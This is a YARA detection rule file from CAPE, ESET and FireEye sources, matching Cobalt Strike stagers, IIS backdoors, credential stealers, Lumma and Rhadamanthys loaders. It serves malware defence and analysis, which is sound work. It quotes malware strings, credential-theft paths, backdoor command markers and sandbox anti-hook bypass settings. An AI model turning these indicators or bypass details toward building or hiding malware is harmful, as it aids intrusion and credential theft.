/*
 * Vigil Bundled Community YARA Rules (curated from YARA-Forge Core 2026-12-27)
 * Only repositories with explicit GPL-3.0-compatible licenses (MIT, BSD, Apache-2.0, GPL-3.0) are included.
 * See THIRD_PARTY_NOTICES.md for full attribution and license details.
 */

rule CAPE_Cobaltstrikestager
{
	meta:
		description = "Cobalt Strike Stager Payload"
		author = "@dan__mayer <daniel@stairwell.com>"
		id = "eedf71b1-9f27-5a6f-afe8-3ddae47f9a06"
		date = "2023-01-18"
		modified = "2023-01-18"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/data/yara/CAPE/CobaltStrikeStager.yar#L1-L15"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "6a55b0c3ab5f557dfb7a3f8bd616ede1bd9b93198590fc9d52aa19c1154388c5"
		score = 75
		quality = 70
		tags = ""
		cape_type = "CobaltStrikeStager Payload"

	strings:
		$smb = { 68 00 B0 04 00 68 00 B0 04 00 6A 01 6A 06 6A 03 52 68 45 70 DF D4 }
		$http_x86 = { 68 6E 65 74 00 68 77 69 6E 69 54 68 4C 77 26 07 }
		$http_x64 = { 49 BE 77 69 6E 69 6E 65 74 00 41 56 49 89 E6 4C 89 F1 41 BA 4C 77 26 07 }
		$dns = { 68 00 10 00 00 68 FF FF 07 00 6A 00 68 58 A4 53 E5 }

	condition:
		any of them
}

rule CAPE_Vbcrypter
{
	meta:
		description = "VBCrypter anti-hook Bypass"
		author = "kevoreilly"
		id = "2e010dfd-5096-5e81-af9b-174322a47d87"
		date = "2021-03-28"
		modified = "2021-03-28"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/analyzer/windows/data/yara/VBCrypter.yar#L1-L11"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "a62bca62ab624ab1a2c2e612c5b7e6d543006026a49c07c46800499e31e41c4e"
		score = 75
		quality = 70
		tags = ""
		cape_options = "bp0=$antihook-12,action0=jmp,count=0"

	strings:
		$antihook = {43 39 C3 0F 84 ?? 00 00 00 80 3B B8 75 ?? 83 7B 01 00 75 ?? 80 7B 05 BA 75 ?? 8B 53 06 83 C3 0A 31 C9}

	condition:
		any of them
}

rule CAPE_Icedidhook
{
	meta:
		description = "IcedID hook fix"
		author = "kevoreilly"
		id = "011c9cb7-8080-5f8a-9dca-6397e9bf7bf6"
		date = "2021-03-30"
		modified = "2023-11-28"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/analyzer/windows/data/yara/IcedID.yar#L15-L25"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "fd62e0ed6f2a18472fa9336daee0e8a3a55e21779a8385394e85f96da928e24f"
		score = 75
		quality = 70
		tags = ""
		cape_options = "ntdll-protect=0"

	strings:
		$hook = {C6 06 E9 83 E8 05 89 46 01 8D 45 ?? 50 FF 75 ?? 6A 05 56 6A FF E8 2D FA FF FF}

	condition:
		any of them
}

rule CAPE_Lummaremap
{
	meta:
		description = "Lumma ntdll-remap bypass"
		author = "kevoreilly"
		id = "93ae37d1-a38a-5f96-8bb3-cc648a49b588"
		date = "2024-01-05"
		modified = "2024-05-09"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/analyzer/windows/data/yara/Lumma.yar#L16-L27"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "51093379fbd041f75bdfe161bc9dfcc7d782c23ce16d625ca558bb58d8d57713"
		score = 75
		quality = 70
		tags = ""
		cape_options = "ntdll-remap=0"
		packed = "7972cbf2c143cea3f90f4d8a9ed3d39ac13980adfdcf8ff766b574e2bbcef1b4"

	strings:
		$remap = {C6 44 24 20 00 C7 44 24 1C C2 00 00 90 C7 44 24 18 00 00 FF D2 C7 44 24 14 00 BA 00 00 C7 44 24 10 B8 00 00 00 8B ?? 89 44 24 11}

	condition:
		any of them
}

rule CAPE_Rhadamanthys_1
{
	meta:
		description = "No description has been set in the source file - CAPE"
		author = "kevoreilly"
		id = "d9d387e1-76b3-55f6-a40f-a8c9cb9e9bea"
		date = "2023-01-25"
		modified = "2025-11-11"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/analyzer/windows/data/yara/Rhadamanthys.yar#L1-L13"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "3c8fbfe14f81e099fc900023d9c856e3f45b99af38889ed952b2ac67a636f51d"
		score = 75
		quality = 70
		tags = ""
		cape_options = "bp0=$conf-11,hc0=1,action0=setdump:edx::ebx,bp1=$conf+64,hc1=1,action1=dump,count=0,typestring=Rhadamanthys Config,ntdll-protect=0"
		packed = "9e28586ab70b1abdccfe087d81e326a0703f75e9551ced187d37c51130ad02f5"

	strings:
		$rc4 = {88 4C 01 08 41 81 F9 00 01 00 00 7C F3 89 75 08 33 FF 8B 4D 08 3B 4D 10 72 04 83 65 08 00}
		$code = {8B 4D FC 3B CF 8B C1 74 0D 83 78 04 02 74 1C 8B 40 1C 3B C7 75 F3 3B CF 8B C1 74 57 83 78 04 17 74 09 8B 40 1C 3B C7 75 F3 EB}
		$conf = {46 BB FF 00 00 00 23 F3 0F B6 44 31 08 03 F8 23 FB 0F B6 5C 39 08 88 5C 31 08 88 44 39 08 02 C3 8B 5D 08 0F B6 C0 8A 44 08 08}

	condition:
		2 of them
}

rule CAPE_Rhadunhook
{
	meta:
		description = "No description has been set in the source file - CAPE"
		author = "Kevin O'Reilly"
		id = "7bbeeb3a-9437-50d8-89e6-306a07886a17"
		date = "2023-01-25"
		modified = "2025-11-11"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/analyzer/windows/data/yara/Rhadamanthys.yar#L26-L36"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "f2da2f1ee6b0a3b9fe58b2c35ccf0a0f6dee44228ec92659370d30defdef7ea3"
		score = 75
		quality = 70
		tags = ""
		cape_options = "bp0=$scan*,action0=scan:rbx,count=0,patch=$target+21:9090"
		packed = "dd4af0f1888977f6d9eb820b19f4afc2a73d1c494a132ab4261498328005dda7"

	strings:
		$scan = {48 85 DB 0F 84 E1 00 00 00 4C 8D 44 24 70 48 8D 54 24 40 48 8B CE 44 89 7C 24 50 4C 89 64 24 40 48 C7 44 24 48 00 00 00 00 C6 44 24 54 00 FF}
		$target = {4D 85 C9 48 8B C6 4A 8D 0C 1E 74 15 48 2B D8 49 2B DB 8A 04 0B 88 01 48 83 C1 01 49 83 E9 01 75 F1 5F 5E 5D 5B C3}

	condition:
		any of them
}

rule CAPE_Slowloader
{
	meta:
		description = "SlowLoader detonation aide for slow cpus (thread race)"
		author = "kevoreilly"
		id = "05724bf4-b767-542d-a2dd-a9ae3e5ea5cc"
		date = "2024-09-23"
		modified = "2024-09-23"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/analyzer/windows/data/yara/SlowLoader.yar#L1-L12"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "f07528c646ebd980a5e843caa4a4715e31b22c3cd091576600e9fe45d7fc2fe4"
		score = 75
		quality = 70
		tags = ""
		cape_options = "break-on-return=CreateProcessA,action0=sleep:1000,count=0"
		packed = "f6eeb73ffb3e6d6cc48f74344cb590614db7e3116ba00a52aefd7dff468a60a5"

	strings:
		$code = {0F B6 44 07 08 0F B6 54 1F 08 03 C2 25 FF 00 00 80 79 07 48 0D 00 FF FF FF 40 89 45 ?? 6A 00}

	condition:
		any of them
}

rule CAPE_Privateloader
{
	meta:
		description = "PrivateLoader indirect syscall capture"
		author = "kevoreilly"
		id = "3a0b16da-ec84-5761-bcf2-106362c5667d"
		date = "2024-10-04"
		modified = "2024-10-04"
		reference = "https://github.com/kevoreilly/CAPEv2"
		source_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/analyzer/windows/data/yara/PrivateLoader.yar#L1-L12"
		license_url = "https://github.com/kevoreilly/CAPEv2/blob/750b10513ffe0d5e6e0f47b306bc790c608e9ff2/LICENSE"
		logic_hash = "204a86bb3743f19fed0fe55ff5ccd716661f7f315b5966a29e434ccb3e160526"
		score = 75
		quality = 70
		tags = ""
		cape_options = "clear,sysbp=$syscall*-2"
		packed = "075d0dafd7b794fbabaf53d38895cfd7cffed4a3fe093b0fc7853f3b3ce642a4"

	strings:
		$syscall = {48 31 C0 4C 8B 19 8B 41 10 48 8B 49 08 49 89 CA 41 FF E3}

	condition:
		any of them
}

rule ESET_Mozi_Killswitch : FILE
{
	meta:
		description = "Mozi botnet kill switch"
		author = "Ivan Besina"
		id = "e3d34ae0-de06-5ff4-b44b-44d264b6dd29"
		date = "2023-09-29"
		modified = "2023-10-31"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/mozi/mozi.yar#L32-L51"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "90eaed2f7f5595b145b2678a46ef6179082192215369fa9235024b0ce1574a49"
		score = 75
		quality = 80
		tags = "FILE"
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$iptables1 = "iptables -I INPUT  -p tcp --destination-port 7547 -j DROP"
		$iptables2 = "iptables -I OUTPUT -p tcp --sport 30005 -j DROP"
		$haha = "/haha"
		$networks = "/usr/networks"

	condition:
		all of them and filesize < 500KB
}

rule ESET_IIS_Group02
{
	meta:
		description = "Detects Group 2 native IIS malware family"
		author = "ESET Research"
		id = "5aa215bf-942a-5292-b6cf-7d49e8b5739b"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L134-L155"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "39e75bfb7768d2a706853c2e2bedd4ccdea4e437c8f1b837e2748163f270c151"
		score = 75
		quality = 76
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "HttpModule.pdb" ascii wide
		$s2 = "([\\w+%]+)=([^&]*)"
		$s3 = "([\\w+%]+)=([^!]*)"
		$s4 = "cmd.exe"
		$s5 = "C:\\Users\\Iso\\Documents\\Visual Studio 2013\\Projects\\IIS 5\\x64\\Release\\Vi.pdb" ascii wide
		$s6 = "AVRSAFunction"

	condition:
		ESET_IIS_Native_Module_PRIVATE and 3 of ( $s* )
}

rule ESET_IIS_Group03
{
	meta:
		description = "Detects Group 3 native IIS malware family"
		author = "ESET Research"
		id = "3ee3b874-12f3-5b36-87ab-e6a41f91a58d"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L157-L176"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "8052d8be5cc67e9deb993101411fe534f7e099c1cae04566e61f8e3a2ebb40bd"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "IIS-Backdoor.dll"
		$s2 = "CryptStringToBinaryA"
		$s3 = "CreateProcessA"
		$s4 = "X-Cookie"

	condition:
		ESET_IIS_Native_Module_PRIVATE and 3 of ( $s* )
}

rule ESET_IIS_Group04_Rgdoor
{
	meta:
		description = "Detects Group 4 native IIS malware family (RGDoor)"
		author = "ESET Research"
		id = "1a7a5e78-c0e4-5357-beb5-a9dfc131693a"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L178-L199"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "9a8253932037cdc88a9ecba8b938a974c230683e7416e70336659fbfd23d6080"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$i1 = "RGSESSIONID="
		$s2 = "upload$"
		$s3 = "download$"
		$s4 = "cmd$"
		$s5 = "cmd.exe"

	condition:
		ESET_IIS_Native_Module_PRIVATE and ( $i1 or all of ( $s* ) )
}

rule ESET_IIS_Group05_Iistealer
{
	meta:
		description = "Detects Group 5 native IIS malware family (IIStealer)"
		author = "ESET Research"
		id = "95c6854b-d6c6-5011-9912-9c6d21797595"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L201-L232"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "d92bb7ae81b35a13069e887147ef1795440cc59a39c5795d709299e7938303b3"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "tojLrGzFMbcDTKcH" ascii wide
		$s2 = "4vUOj3IutgtrpVwh" ascii wide
		$s3 = "SoUnRCxgREXMu9bM" ascii wide
		$s4 = "9Zr1Z78OkgaXj1Xr" ascii wide
		$s5 = "cache.txt" ascii wide
		$s6 = "/checkout/checkout.aspx" ascii wide
		$s7 = "/checkout/Payment.aspx" ascii wide
		$s8 = "/privacy.aspx"
		$s9 = "X-IIS-Data"
		$s10 = "POST"
		$s11 = {C7 ?? CF 2F 00 63 00 C7 ?? D3 68 00 65 00 C7 ?? D7 63 00 6B 00 C7 ?? DB 6F 00 75 00 C7 ?? DF 74 00 2F 00 C7 ?? E3 63 00 68 00 C7 ?? E7 65 00 63 00 C7 ?? EB 6B 00 6F 00 C7 ?? EF 75 00 74 00 C7 ?? F3 2E 00 61 00 C7 ?? F7 73 00 70 00 C7 ?? FB 78 00 00 00}
		$s12 = {C7 ?? AF 2F 00 70 00 C7 ?? B3 72 00 69 00 C7 ?? B7 76 00 61 00 C7 ?? BB 63 00 79 00 C7 ?? BF 2E 00 61 00 C7 ?? C3 73 00 70 00 C7 ?? C7 78 00 00 00}

	condition:
		ESET_IIS_Native_Module_PRIVATE and 3 of ( $s* )
}

rule ESET_IIS_Group06_ISN
{
	meta:
		description = "Detects Group 6 native IIS malware family (ISN)"
		author = "ESET Research"
		id = "ae341337-37cc-53c5-8b31-a4e4400518f4"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L234-L259"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "666b8dc2ca3fbfd36459876a6ac89fe0e30de282a6c0c123f2d5f9a0a77e5eab"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "isn7 config reloaded"
		$s2 = "isn7 config NOT reloaded, not found or empty"
		$s3 = "isn7 log deleted"
		$s4 = "isn7 log not deleted, ERROR 0x%X"
		$s5 = "isn7 log NOT found"
		$s6 = "isn_reloadconfig"
		$s7 = "D:\\soft\\Programming\\C++\\projects\\isapi\\isn7"
		$s8 = "get POST failed %d"
		$s9 = "isn7.dll"

	condition:
		ESET_IIS_Native_Module_PRIVATE and 3 of ( $s* )
}

rule ESET_IIS_Group07_Iispy
{
	meta:
		description = "Detects Group 7 native IIS malware family (IISpy)"
		author = "ESET Research"
		id = "9f6d3fbc-7abb-52bc-9213-a028967ef386"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L261-L296"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "27327dc1f0e5d30804a81ec98a1746a056b131ae28dba780612b2660c38dfa15"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "/credential/username"
		$s2 = "/credential/password"
		$s3 = "/computer/domain"
		$s4 = "/computer/name"
		$s5 = "/password"
		$s6 = "/cmd"
		$s7 = "%.8s%.8s=%.8s%.16s%.8s%.16s"
		$s8 = "ImpersonateLoggedOnUser"
		$s9 = "WNetAddConnection2W"
		$t1 = "X-Forwarded-Proto"
		$t2 = "Sec-Fetch-Mode"
		$t3 = "Sec-Fetch-Site"
		$t4 = "Cookie"
		$t5 = {49 45 4E 44 AE 42 60 82}
		$t6 = {89 50 4E 47 0D 0A 1A 0A 00 00 00 0D 49 48 44 52}

	condition:
		ESET_IIS_Native_Module_PRIVATE and 2 of ( $s* ) and any of ( $t* )
}

rule ESET_IIS_Group10
{
	meta:
		description = "Detects Group 10 native IIS malware family"
		author = "ESET Research"
		id = "d64961ae-f49f-5c83-a9bc-726b11180c68"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L389-L423"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "d175aac990d8bf2dc65c0b04e50b6c6dd9935368929051779e5f94707e59f0e4"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "IIS7.dll"
		$s2 = "<title>(.*?)title(.*?)>"
		$s3 = "<meta(.*?)name(.*?)=(.*?)keywords(.*?)>"
		$s4 = "<meta(.*?)name(.*?)=(.*?)description(.*?)>"
		$s5 = "js.breakavs.co"
		$s6 = "&#24494;&#20449;&#32676;&#45;&#36187;&#36710;&#80;&#75;&#49;&#48;&#32676;&#12304;&#36827;&#32676;&#24494;&#20449;&#102;&#117;&#110;&#53;&#55;&#54;&#52;&#52;&#12305;&#95;&#24184;&#36816;&#39134;&#33351;&#95;&#24184;&#36816;&#50;&#56;&#32676;"
		$s7 = "&#21271;&#20140;&#36187;&#36710;&#24494;&#20449;&#32676;&#44;&#21271;&#20140;&#24494;&#20449;&#36187;&#36710;&#32676;&#44;&#21271;&#20140;&#36187;&#36710;&#24494;&#20449;&#32676;&#44;&#80;&#75;&#49;&#48;&#32676;&#44;&#21271;&#20140;&#36187;&#36710;&#112;&#107;&#49;&#48;&#24494;&#20449;&#32676;&#44;&#80;&#75;&#49;&#48;&#24494;&#20449;&#32676;&#44;&#36187;&#36710;&#24494;&#20449;&#32676;&#44;&#21271;&#20140;&#36187;&#36710;&#32676;&#44;"
		$s8 = "&#21271;&#20140;&#36187;&#36710;&#24494;&#20449;&#32676;&#44;&#21271;&#20140;&#24494;&#20449;&#36187;&#36710;&#32676;&#12304;&#36827;&#32676;&#24494;&#20449;&#21495;&#102;&#117;&#110;&#53;&#55;&#54;&#52;&#52;&#12305;&#21271;&#20140;&#24494;&#20449;&#36187;&#36710;&#32676;&#44;&#21271;&#20140;&#24494;&#20449;&#36187;&#36710;"
		$e1 = "Baiduspider"
		$e2 = "Sosospider"
		$e3 = "Sogou web spider"
		$e4 = "360Spider"
		$e5 = "YisouSpider"
		$e6 = "sogou.com"
		$e7 = "soso.com"
		$e8 = "uc.cn"
		$e9 = "baidu.com"
		$e10 = "sm.cn"

	condition:
		ESET_IIS_Native_Module_PRIVATE and 2 of ( $e* ) and 3 of ( $s* )
}

rule ESET_IIS_Group11
{
	meta:
		description = "Detects Group 11 native IIS malware family"
		author = "ESET Research"
		id = "77639335-aca9-5d27-b4a9-eb5c5e316d01"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L425-L455"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "4ebbd212f30697bab9245e68da61498f8be0775f19fc8c0441b526c3cf9f9434"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "DnsQuery_A"
		$s2 = "&reurl="
		$s3 = "&jump=1"
		$s4 = "JVVRaeof"
		$s5 = "ncpmg::0"
		$s6 = "zkpzz0cnnuqwnw0eqo"
		$s7 = "jvvr<11yyy0cnnuqwnw0eqo130rjrAeofqwv?"

	condition:
		ESET_IIS_Native_Module_PRIVATE and 3 of ( $s* )
}

rule ESET_IIS_Group13_Iiserpent
{
	meta:
		description = "Detects Group 13 native IIS malware family (IISerpent)"
		author = "ESET Research"
		id = "174ff2ac-6501-5083-a884-9557856666eb"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L497-L523"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "665a2707021d42b2fb75b4463649cf5b05708f2b4b3c337b9995d696d7921a26"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "/mconfig/lunlian.txt"
		$s2 = "http://sb.qrfy.ne"
		$s3 = "folderlinkpath"
		$s4 = "folderlinkcount"
		$s5 = "onlymobilespider"
		$s6 = "redirectreferer"
		$s7 = "loadSuccessfull : "
		$s8 = "spider"
		$s9 = "<a href="
		$s11 = "?ReloadModuleConfig=1"
		$s12 = "?DisplayModuleConfig=1"

	condition:
		ESET_IIS_Native_Module_PRIVATE and 5 of them
}

rule ESET_IIS_Group14
{
	meta:
		description = "Detects Group 14 native IIS malware family"
		author = "ESET Research"
		id = "c4cd7700-e005-5e50-9b22-7825b850b52a"
		date = "2021-08-04"
		modified = "2021-08-04"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/badiis/badiis.yar#L525-L552"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "74885906731486ab6e85c0d1c313c2e85717d4d4e48cd2c9898762e984444397"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$i1 = "agent-self: %s"
		$i2 = "/utf.php?key="
		$i3 = "/self.php?v="
		$i4 = "<script type=\"text/javascript\" src=\"//speed.wlaspsd.co"
		$i5 = "now.asmkpo.co"
		$s1 = "Baiduspider"
		$s2 = "360Spider"
		$s3 = "Sogou"
		$s4 = "YisouSpider"
		$s6 = "HTTP_X_FORWARDED_FOR"

	condition:
		ESET_IIS_Native_Module_PRIVATE and 2 of ( $i* ) or 5 of them
}

rule ESET_Apt_Windows_TA410_X4_Strings
{
	meta:
		description = "Matches various strings found in TA410 X4"
		author = "ESET Research"
		id = "e6af4516-8b79-5182-8571-7dd530632ddc"
		date = "2020-10-09"
		modified = "2022-04-27"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/ta410/ta410.yar#L109-L125"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "d4b2321a6d0eb0ca8d7c47596af2a45c22b3aef15d1832d64d6588a62cab312a"
		score = 75
		quality = 74
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$s1 = "[X]InLoadSC" ascii wide nocase
		$s3 = "MachineKeys\\Log\\rsa.txt" ascii wide nocase
		$s4 = "MachineKeys\\Log\\output.log" ascii wide nocase

	condition:
		any of them
}

rule ESET_Kobalos_Ssh_Credential_Stealer
{
	meta:
		description = "Kobalos SSH credential stealer seen in OpenSSH client"
		author = "Marc-Etienne M.Léveillé"
		id = "b1fc5163-de48-57fc-8ae7-1f2be6c64d8a"
		date = "2020-11-02"
		modified = "2021-02-01"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/kobalos/kobalos.yar#L58-L73"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		logic_hash = "be238f5c2cc976a5638584a8c0fc580f2076735aadfe374e8d4162ba723bce10"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"
		version = "1"

	strings:
		$ = "user: %.128s host: %.128s port %05d user: %.128s password: %.128s"

	condition:
		any of them
}

rule ESET_Sparklinggoblin_Mutex
{
	meta:
		description = "SparklingGoblin ChaCha20 loaders mutexes"
		author = "ESET Research"
		id = "e33d2bc1-29d6-5117-8e0f-31f8bced0979"
		date = "2021-05-20"
		modified = "2021-08-26"
		reference = "https://github.com/eset/malware-ioc/"
		source_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/sparklinggoblin/SparklingGoblin.yar#L465-L489"
		license_url = "https://github.com/eset/malware-ioc/blob/b32ec0c4fba9c45421d72749fe09ae8b703d318f/LICENSE"
		hash = "2edbea43f5c40c867e5b6bbd93cc972525df598b"
		hash = "b6d245d3d49b06645c0578804064ce0c072cbe0f"
		hash = "8be6d5f040d0085c62b1459afc627707b0de89cf"
		hash = "4668302969fe122874fb2447a80378dcb671c86b"
		hash = "9bdecb08e16a23d271d0a3e836d9e7f83d7e2c3b"
		hash = "9ce7650f2c08c391a35d69956e171932d116b8bd"
		logic_hash = "00fbd514c8e2d6dea3b0f175e857a613e158b64caf1f970e814d62f1ebe9d35c"
		score = 75
		quality = 80
		tags = ""
		license = "BSD 2-Clause"

	strings:
		$mutex_1 = "kREwdFrOlvASgP4zWZyV89m6T2K0bIno"
		$mutex_2 = "v5EPQFOImpTLaGZes3Nl1JSKHku8AyCw"

	condition:
		any of them
}

rule FIREEYE_RT_Trojan_Macro_RESUMEPLEASE_1
{
	meta:
		description = "No description has been set in the source file - FireEye-RT"
		author = "FireEye"
		id = "068662f6-28b8-5538-8bc3-6506565305ae"
		date = "2020-12-08"
		modified = "2020-12-09"
		reference = "https://github.com/mandiant/red_team_tool_countermeasures/"
		source_url = "https://github.com/mandiant/red_team_tool_countermeasures//blob/3561b71724dbfa3e2bb78106aaa2d7f8b892c43b/rules/RESUMEPLEASE/production/yara/Trojan_Macro_RESUMEPLEASE_1.yar#L4-L21"
		license_url = "https://github.com/mandiant/red_team_tool_countermeasures//blob/3561b71724dbfa3e2bb78106aaa2d7f8b892c43b/LICENSE.txt"
		hash = "d5d3d23c8573d999f1c48d3e211b1066"
		logic_hash = "040457bc446e496431129ff4623ddda5d9c2ce339ba65a7fbe42114626f36c60"
		score = 75
		quality = 75
		tags = ""
		date_created = "2020-12-01"
		date_modified = "2020-12-01"
		rev = 1

	strings:
		$str00 = "For Binary As"
		$str01 = "Range.Text"
		$str02 = "Environ("
		$str03 = "CByte("
		$str04 = ".SpawnInstance_"
		$str05 = ".Create("

	condition:
		all of them
}

rule FIREEYE_RT_APT_Builder_PY_REDFLARE_1
{
	meta:
		description = "No description has been set in the source file - FireEye-RT"
		author = "FireEye"
		id = "3b5ad25d-ce66-572e-9a91-40a73b8fd447"
		date = "2020-12-08"
		modified = "2020-12-09"
		reference = "https://github.com/mandiant/red_team_tool_countermeasures/"
		source_url = "https://github.com/mandiant/red_team_tool_countermeasures//blob/3561b71724dbfa3e2bb78106aaa2d7f8b892c43b/rules/REDFLARE/production/yara/APT_Builder_PY_REDFLARE_1.yar#L4-L22"
		license_url = "https://github.com/mandiant/red_team_tool_countermeasures//blob/3561b71724dbfa3e2bb78106aaa2d7f8b892c43b/LICENSE.txt"
		hash = "d0a830403e56ebaa4bfbe87dbfdee44f"
		logic_hash = "1948cadb7242eb69bffbc222802ce9c1af38d7a846da09b6343b1449fe054e42"
		score = 75
		quality = 75
		tags = ""
		date_created = "2020-11-27"
		date_modified = "2020-11-27"
		rev = 1

